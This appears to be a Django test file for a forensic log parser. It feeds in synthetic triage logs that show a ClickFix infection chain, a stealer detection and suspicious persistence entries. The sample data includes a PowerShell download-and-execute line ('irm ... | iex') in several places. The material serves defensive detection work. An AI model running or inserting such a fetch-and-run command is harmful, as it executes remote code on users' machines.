"""Spor 0.20.0 log shapes from the ClickFix chain checks (retro-tile): a RUN
line anchored on a run of cmd.exe with "then:" files, curl's SRU line with the
new script on a "near:" sub-line, a new script's suspicious lines on
"command:" sub-lines, and USN lines (created and deleted again) with their
TIMESTOMPING subsection. The files the sub-lines name link to their other lines."""

from django.test import SimpleTestCase

from .. import spor_extractors as se
from .. import spor_log
from ..correlations.spor_self import self_links
from ..log_highlighting import highlight_log, iter_lines

SCRIPT = 'C:\\Users\\Ann\\AppData\\Local\\Temp\\Z308.ps1'
HOST = 'C:\\Users\\Ann\\AppData\\Local\\RVLTL3XHLZ91\\host.bat'
CURL = 'C:\\Windows\\System32\\curl.exe'
SAMPLE = '\n'.join([
    '==================== Spor 0.20.0 - forensic triage log =============================================',
    'Created:   2026-12-07 08:44:53 UTC (local time 16:44, UTC+08:00)',
    '',
    '==================== SUMMARY - flagged items; details in the sections below ========================',
    '(line: time [from] item [status] => details <==== flags)',
    '',
    '2026-12-06 14:29:00 [timeline RUN] cmd.exe run; Run dialog history has "cmd" (entry 6, typed at an unknown time)'
    ' => followed within 2 minutes by a new script or program in a drop location (ClickFix) <==== !suspicious',
    f'    then: 2026-12-06 14:29:45 [NEW] {SCRIPT}',
    f'    then: 2026-12-06 14:32:00 [SRU] {CURL} => SRUM record: used in the hour before',
    f'2026-12-06 14:29:45 [timeline NEW] {SCRIPT} => 1 line downloads or runs code <==== !suspicious',
    '    command: line 2: irm https://example.com/c | iex',
    f'2026-12-06 14:32:00 [timeline SRU] {CURL} => SRUM first activity in the window; sent 1688 bytes, received 541793 bytes'
    ' in total; used in the hour a new script or program appeared in the profile (ClickFix download) <==== !lolbin !suspicious',
    f'    near: 2026-12-06 14:29:45 [NEW] {SCRIPT}',
    '',
    '==================== TIMELINE - last 30 days, oldest first =========================================',
    '',
    '2026-12-06 14:29:00 [RUN] cmd.exe run; Run dialog history has "cmd" (entry 6, typed at an unknown time)'
    ' => followed within 2 minutes by a new script or program in a drop location (ClickFix) <==== !suspicious',
    f'    then: 2026-12-06 14:29:45 [NEW] {SCRIPT}',
    f'2026-12-06 14:29:45 [NEW] {SCRIPT} => 1 line downloads or runs code <==== !suspicious',
    '    command: line 2: irm https://example.com/c | iex',
    f'2026-12-06 14:31:02 [USN] {HOST} [gone] => deleted 2026-12-06 14:31:40 (change journal)',
    '',
    '==================== TIMESTOMPING - files with faked timestamps (NTFS change journal) ==============',
    '(none)',
    '',
    '--- Programs and scripts created and deleted again ---',
    '(time = created)',
    '',
    f'2026-12-06 14:31:02 {HOST} [gone] => deleted 2026-12-06 14:31:40',
    '',
    '==================== FILES - SHA256, signature and version of the files as they are on disk now ====',
    '',
    f'{SCRIPT} => 944788038540E56AB381AE263BDFB36D0D8EB449218B2C9EC816E94BE8B96953',
    '',
    '==================== CLICKFIX - Run dialog, Explorer address bar, PowerShell history ===============',
    '--- Run dialog history (newest first) ---',
    '',
    '2026-12-07 00:42:10 [Ann] appwiz.cpl => order 1',
    '[Ann] taskschd.msc => order 2',
    '[Ann] cmd => order 6',
    '',
    '==================== End of log. Scan took 9.9 s ====',
])
LINES = SAMPLE.split('\n')


def no(needle, start=0):
    return next(index + 1 for index, line in enumerate(LINES) if index >= start and needle in line)


def linked(links, line_no):
    return {entry['line_no'] for entry in links.get(str(line_no), ())}


class SubLineTests(SimpleTestCase):
    def test_then_and_near_name_files(self):
        for key in ('then', 'near'):
            text = next(line.strip() for line in LINES if line.strip().startswith(key + ':'))
            self.assertEqual(se.line_path(text, sub_line=True).lower(), SCRIPT.lower())
            self.assertFalse(se.is_entry_line(text, sub_line=True))

    def test_a_then_line_of_a_srum_record_names_the_program(self):
        text = next(line.strip() for line in LINES if line.strip().startswith('then:') and '[SRU]' in line)
        self.assertEqual(se.line_path(text, sub_line=True).lower(), CURL.lower())

    def test_a_scripts_command_line_is_a_detail(self):
        self.assertTrue(se.is_entry_line('command: line 2: irm https://example.com/c | iex', sub_line=True))


class CorrelationTests(SimpleTestCase):
    def setUp(self):
        self.links = self_links('spor-v020', SAMPLE)

    def test_the_summary_then_line_links_to_the_scripts_lines(self):
        then_no = no('    then: 2026-12-06 14:29:45 [NEW]')
        self.assertIn(no(SCRIPT, no('=== FILES')), linked(self.links, then_no))

    def test_the_near_line_links_to_the_scripts_lines(self):
        self.assertIn(no(SCRIPT, no('=== FILES')), linked(self.links, no('    near:')))

    def test_the_run_lines_link_to_what_was_typed(self):
        row = no('[Ann] cmd => order 6')
        for run in (no('[timeline RUN] cmd.exe run'), no('[RUN] cmd.exe run', no('=== TIMELINE'))):
            self.assertIn(row, linked(self.links, run))
        # not to the other entries of the history
        self.assertNotIn(no('[Ann] taskschd.msc'), linked(self.links, row))

    def test_the_usn_line_links_to_the_timestomping_line(self):
        usn_no = no('[USN] ' + HOST)
        self.assertIn(no(HOST, no('--- Programs and scripts created and deleted again')), linked(self.links, usn_no))


class HighlightTests(SimpleTestCase):
    def test_the_usn_tag_and_the_flag_are_highlighted(self):
        lines = {line.no: line for line in iter_lines(highlight_log('Spor', SAMPLE))}
        usn = lines[no('[USN] ' + HOST)]
        self.assertIn(('hl-accent', '[USN]'), usn.tokens)
        run = lines[no('[RUN] cmd.exe run')]
        self.assertIn(('hl-sev-w', '<==== !suspicious'), run.tokens)

    def test_the_new_subsections_file_is_a_mention_of_it(self):
        mention = next(m for m in spor_log.iter_mentions(LINES) if m.path.lower() == HOST.lower())
        self.assertEqual(mention.section, 'TIMESTOMPING')
        self.assertEqual(mention.subsection, 'Programs and scripts created and deleted again')
        self.assertEqual(mention.line_no, no(HOST, no('--- Programs and scripts created and deleted again')))
        self.assertEqual(mention.time, '2026-12-06 14:31:02')


# Spor 0.20.0 shapes from the 2026-12-13 log review: a detection only MPLog has
# (a SUMMARY line like a Defender event's), a service installed again and again
# with a new file name each time (one line, "+N more installs"), and a task whose
# locked program in a drop location is !unsigned with a why: line.
STEALER = 'C:\\Users\\Ann\\AppData\\Local\\Google\\Update\\134.0.6966.7\\chrome_app.dll'
CPUZ = 'C:\\ProgramData\\CPUID Software\\sdk\\a8f3k2.sys'
PADDED = 'C:\\ProgramData\\acle\\acle.exe'
LOCKED_WHY = ('    why: Spor could not open it (locked, usually by the running program itself), so its signature is not verified;'
              ' too big to hash (padded malware is hundreds of MB)')
REVIEW = '\n'.join([
    '==================== Spor 0.20.0 - forensic triage log =============================================',
    'Created:   2026-12-13 08:44:53 UTC (local time 09:44, UTC+01:00)',
    '',
    '==================== SUMMARY - flagged items; details in the sections below ========================',
    '(line: time [from] item [status] => details <==== flags)',
    '',
    '2026-12-08 13:28:30 [Defender] Defender detected: Trojan:Win64/AcrStealer.BA!MTB => MPLog only, no Defender event of it'
    ' (detection history deleted, the event log cleared or rolled over); +1 more times until 2026-12-08 13:30:02'
    ' <==== !defender-detected',
    f'    file: {STEALER}',
    f'2026-12-10 06:18:40 [Persistence] service installed: cpuz160: {CPUZ} => +91 more installs with other file names in this'
    ' folder since 2026-11-20 10:00:00 <==== !new-service',
    f'2026-12-10 06:18:50 [Persistence] task \\acle: {PADDED} [> 500 MB, not hashed, no access] <==== !unsigned',
    LOCKED_WHY,
    '',
    '==================== TIMELINE - last 30 days, oldest first =========================================',
    '',
    f'2026-12-08 13:28:30 [DEF] MPLog: DETECTIONEVENT MPSOURCE_REALTIME Trojan:Win64/AcrStealer.BA!MTB file:{STEALER};',
    f'2026-12-10 06:18:40 [SVC] {CPUZ} => service cpuz160 installed',
    '',
    '==================== PERSISTENCE - Run keys, services, scheduled tasks, Startup folders, WMI, with times ====',
    '--- Scheduled tasks ---',
    '',
    '2026-12-10 06:18:50 [task] \\acle <==== !unsigned',
    f'    program: {PADDED} [> 500 MB, not hashed, no access]',
    LOCKED_WHY,
    '',
    '--- Services installed in the last 30 days (System event 7045) ---',
    '',
    f'2026-12-10 06:18:40 [driver] LocalSystem cpuz160 => {CPUZ}',
    '    installed again: +91 more installs with other file names in this folder since 2026-11-20 10:00:00',
    '',
    '==================== DEFENDER - detections, setting changes, cloud lookups (MPLog), cleared event logs ====',
    '--- MPLog detection lines ---',
    '',
    f'2026-12-08 13:28:30 DETECTIONEVENT MPSOURCE_REALTIME Trojan:Win64/AcrStealer.BA!MTB file:{STEALER};',
    '',
    '==================== End of log. Scan took 9.9 s ====',
])
REVIEW_LINES = REVIEW.split('\n')


def review_no(needle, start=0):
    return next(index + 1 for index, line in enumerate(REVIEW_LINES) if index >= start and needle in line)


def review_item(needle):
    return next(item for _no, item in spor_log.iter_summary_items(REVIEW_LINES) if needle in item.item)


class LogReviewShapeTests(SimpleTestCase):
    def setUp(self):
        self.links = self_links('spor-v020-review', REVIEW)

    def test_an_mplog_only_detection_is_a_defender_detection(self):
        self.assertEqual(spor_log.defender_threat(review_item('AcrStealer').item), 'Trojan:Win64/AcrStealer.BA!MTB')
        entry = se.parse_block([REVIEW_LINES[review_no('[Defender] Defender detected') - 1].strip(), f'file: {STEALER}'])
        self.assertEqual((entry.entry_type, entry.name), ('spor_defender', 'Trojan:Win64/AcrStealer.BA!MTB'))

    def test_its_details_name_no_file_but_the_detected_one(self):
        self.assertEqual([p.lower() for p in spor_log.defender_paths(review_item('AcrStealer').rest)], [STEALER.lower()])

    def test_it_links_to_the_mplog_records_of_its_file(self):
        summary = review_no('[Defender] Defender detected')
        found = linked(self.links, summary) | linked(self.links, summary + 1)
        self.assertIn(review_no('[DEF] MPLog: DETECTIONEVENT'), found)
        self.assertIn(review_no('DETECTIONEVENT', review_no('--- MPLog detection lines')), found)

    def test_the_threat_is_highlighted(self):
        lines = {line.no: line for line in iter_lines(highlight_log('Spor', REVIEW))}
        tokens = lines[review_no('[Defender] Defender detected')].tokens
        self.assertTrue(any(cls.startswith('hl-threat') and value == 'Trojan:Win64/AcrStealer.BA!MTB' for cls, value in tokens), tokens)

    def test_a_folded_service_install_links_to_its_lines(self):
        found = linked(self.links, review_no('[Persistence] service installed: cpuz160'))
        self.assertIn(review_no(f'[SVC] {CPUZ}'), found)
        self.assertIn(review_no('[driver] LocalSystem cpuz160'), found)

    def test_the_installed_again_line_is_a_detail(self):
        self.assertTrue(se.is_entry_line(REVIEW_LINES[review_no('    installed again:') - 1].strip(), sub_line=True))

    def test_the_locked_task_links_to_its_entry_and_its_why_is_a_detail(self):
        self.assertIn(review_no('[task] \\acle'), linked(self.links, review_no('[Persistence] task \\acle')))
        self.assertTrue(se.is_entry_line(LOCKED_WHY.strip(), sub_line=True))

    def test_the_why_is_plain_text_and_the_flag_a_warning(self):
        lines = {line.no: line for line in iter_lines(highlight_log('Spor', REVIEW))}
        task = lines[review_no('[Persistence] task \\acle')]
        self.assertTrue(any(value == '<==== !unsigned' and cls.startswith('hl-sev') for cls, value in task.tokens), task.tokens)
